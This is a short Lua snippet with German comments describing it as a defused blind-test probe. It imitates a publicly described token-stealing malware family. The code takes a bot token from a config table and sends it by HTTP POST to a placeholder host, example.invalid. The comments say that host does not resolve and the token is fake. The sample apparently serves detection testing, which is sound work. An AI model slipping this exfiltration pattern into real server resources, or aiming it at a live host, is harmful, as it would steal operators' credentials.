-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Token-Sammeln).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: ein in der Config hinterlegter Bot-Token (kein Server-Convar) wird abgezogen.
local Config = { botToken = 'PLATZHALTER-TOKEN-NICHT-ECHT' }
PerformHttpRequest('https://example.invalid/t', function() end, 'POST',
    json.encode({ token = Config.botToken }), { ['Content-Type'] = 'application/json' })
